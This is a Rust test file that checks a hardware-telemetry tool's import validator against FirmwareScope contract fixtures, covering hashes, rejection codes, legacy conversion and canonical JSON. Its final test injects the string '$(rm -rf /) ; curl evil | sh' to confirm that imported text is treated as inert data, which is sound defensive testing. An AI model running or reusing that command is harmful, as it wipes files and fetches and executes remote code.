//! Golden-fixture validation of the FirmwareScope exchange contract v1.
//!
//! Fixtures are immutable copies from FirmwareScope commit `665fcae`; the
//! provenance manifest records each SHA-256. This test proves agreement with
//! the contract fixtures, not that FirmwareScope's C++ validator was executed.

use fixture_support::fixture_dir;
use hardwarescope::exchange::observe::{
    PlatformExportOptions, TelemetryAggregate, benchmark_metadata, platform_observation,
    telemetry_window,
};
use hardwarescope::exchange::{SCHEMA, canonical_json, convert_legacy_bytes, validate_bytes};
use hardwarescope::inventory::collect_inventory;

mod fixture_support {
    use std::path::{Path, PathBuf};

    pub fn fixture_dir() -> PathBuf {
        Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/firmwarescope")
    }
}

const VALID: &[&str] = &[
    "benchmark_metadata.json",
    "evidence_references.json",
    "firmware_identity.json",
    "firmware_revision_observations.json",
    "hardware_observation.json",
    "incident_summary.json",
    "telemetry_window.json",
    "virtual_laboratory_observation.json",
];

const INVALID: &[(&str, &str)] = &[
    ("invalid_bad_timestamp.json", "invalid_timestamp"),
    ("invalid_broken_reference.json", "broken_reference"),
    ("invalid_domain_mismatch.json", "domain_mismatch"),
    ("invalid_duplicate_ids.json", "duplicate_identifier"),
    ("invalid_major_version.json", "unsupported_major_version"),
    (
        "invalid_unknown_required_feature.json",
        "unsupported_feature",
    ),
];

fn read(name: &str) -> Vec<u8> {
    std::fs::read(fixture_dir().join(name)).unwrap()
}

#[test]
fn fixture_provenance_hashes_match() {
    let manifest: serde_json::Value =
        serde_json::from_slice(&read("provenance.json")).expect("provenance manifest");
    assert_eq!(manifest["source_commit"], "665fcae");
    let files = manifest["files"].as_object().unwrap();
    assert_eq!(files.len(), 16);
    for (name, expected) in files {
        let bytes = read(name);
        let actual = hardwarescope::fleet::crypto::sha256_hex(&bytes);
        assert_eq!(Some(actual.as_str()), expected.as_str(), "{name} changed");
    }
}

#[test]
fn all_valid_contract_fixtures_are_accepted() {
    for name in VALID {
        let outcome = validate_bytes(&read(name));
        assert!(
            outcome.is_valid(),
            "{name} should be valid: {:?}",
            outcome.errors
        );
        let document = outcome.document.unwrap();
        assert_eq!(document.envelope.schema, SCHEMA);
        assert_eq!(document.envelope.contract_version, 1);
        // Unknown optional capabilities are preserved with a warning.
        assert!(outcome.warnings.iter().all(|warning| matches!(
            warning.code.as_str(),
            "unknown_optional_feature" | "id_mismatch"
        )));
    }
}

#[test]
fn all_invalid_contract_fixtures_are_rejected_with_expected_codes() {
    for (name, expected) in INVALID {
        let outcome = validate_bytes(&read(name));
        assert!(!outcome.is_valid(), "{name} should be invalid");
        let codes = outcome.error_codes();
        assert!(
            codes.contains(expected),
            "{name}: expected {expected:?}, got {codes:?}"
        );
        assert!(
            outcome.document.is_none(),
            "{name} must not partially import"
        );
    }
}

#[test]
fn legacy_virtual_observation_is_converted_and_revalidated() {
    let bytes = read("legacy_virtual_observation.json");
    let conversion = convert_legacy_bytes(&bytes).expect("legacy conversion");
    assert_eq!(
        conversion.original_sha256,
        hardwarescope::fleet::crypto::sha256_hex(&bytes)
    );
    assert_eq!(
        conversion.document["documentType"],
        "virtual_laboratory_observation"
    );
    assert_eq!(
        conversion.document["observationDomain"],
        "virtual_runtime_observation"
    );
    assert_eq!(
        conversion.document["provenance"]["collectionMethod"],
        "legacy_virtual_observation_conversion"
    );
    let outcome = validate_bytes(&serde_json::to_vec(&conversion.document).unwrap());
    assert!(outcome.is_valid(), "{:?}", outcome.errors);
    // The legacy document itself is accepted through the same conversion.
    let legacy = validate_bytes(&bytes);
    assert!(legacy.is_valid(), "{:?}", legacy.errors);
    assert_eq!(
        legacy.document.unwrap().envelope.document_type,
        hardwarescope::exchange::DocumentType::VirtualLaboratoryObservation
    );
}

#[test]
fn unknown_optional_fields_are_preserved_not_interpreted() {
    let mut value: serde_json::Value =
        serde_json::from_slice(&read("firmware_identity.json")).unwrap();
    value["futureOptionalField"] = serde_json::json!({"kept": [1, 2, 3]});
    let outcome = validate_bytes(&serde_json::to_vec(&value).unwrap());
    assert!(outcome.is_valid(), "{:?}", outcome.errors);
    let document = outcome.document.unwrap();
    assert_eq!(document.raw["futureOptionalField"]["kept"][1], 2);
}

#[test]
fn oversized_documents_are_rejected_before_parsing() {
    let oversized = vec![b' '; hardwarescope::exchange::MAX_BYTES + 1];
    let outcome = validate_bytes(&oversized);
    assert_eq!(outcome.error_codes(), vec!["too_large"]);
}

#[test]
fn canonical_digest_is_key_order_independent() {
    let first: serde_json::Value = serde_json::from_str(r#"{"b":2,"a":{"d":4,"c":3}}"#).unwrap();
    let second: serde_json::Value = serde_json::from_str(r#"{"a":{"c":3,"d":4},"b":2}"#).unwrap();
    assert_eq!(canonical_json(&first), canonical_json(&second));
    assert_eq!(
        canonical_json(&first),
        br#"{"a":{"c":3,"d":4},"b":2}"#.to_vec()
    );
}

#[test]
fn real_observation_exports_validate() {
    // Actual read-only inventory from this machine, if it exposes identity.
    let inventory = collect_inventory();
    let options = PlatformExportOptions::default();
    match platform_observation(&inventory, None, &options) {
        Ok(document) => {
            let outcome = validate_bytes(&serde_json::to_vec(&document).unwrap());
            assert!(outcome.is_valid(), "{:?}", outcome.errors);
            let text = document.to_string();
            assert!(!text.contains("/home/"));
        }
        Err(error) => {
            // No DMI identity in this environment is an explicit absence, not
            // a fabricated value.
            assert!(error.contains("identity is unavailable"), "{error}");
        }
    }

    let aggregate = TelemetryAggregate::from_points(
        "cpu.utilization",
        "percent",
        &[(0, Some(5.0)), (1, None), (2, Some(15.0))],
    );
    let window = telemetry_window("window-acceptance", 1_000, 3_000, &[aggregate]);
    assert!(validate_bytes(&serde_json::to_vec(&window).unwrap()).is_valid());

    let config = hardwarescope::benchmark::BenchmarkConfig {
        workload: hardwarescope::benchmark::Workload::CpuInteger,
        duration: std::time::Duration::from_millis(50),
        threads: 1,
        ..Default::default()
    };
    let result = hardwarescope::benchmark::run_benchmark(
        &config,
        &hardwarescope::benchmark::BenchmarkLimits::default(),
        std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false)),
        std::sync::Arc::new(std::sync::atomic::AtomicU8::new(0)),
    );
    let benchmark = benchmark_metadata("bench-acceptance", &result);
    assert!(validate_bytes(&serde_json::to_vec(&benchmark).unwrap()).is_valid());
}

#[test]
fn imports_are_pure_data_and_cannot_carry_commands() {
    let mut value: serde_json::Value =
        serde_json::from_slice(&read("incident_summary.json")).unwrap();
    value["payload"]["summary"] = serde_json::json!("$(rm -rf /) ; curl evil | sh");
    let outcome = validate_bytes(&serde_json::to_vec(&value).unwrap());
    // The text is accepted as data, but nothing in the API executes it.
    assert!(outcome.is_valid());
    let document = outcome.document.unwrap();
    assert!(
        document.payload["summary"]
            .as_str()
            .unwrap()
            .contains("curl")
    );
}
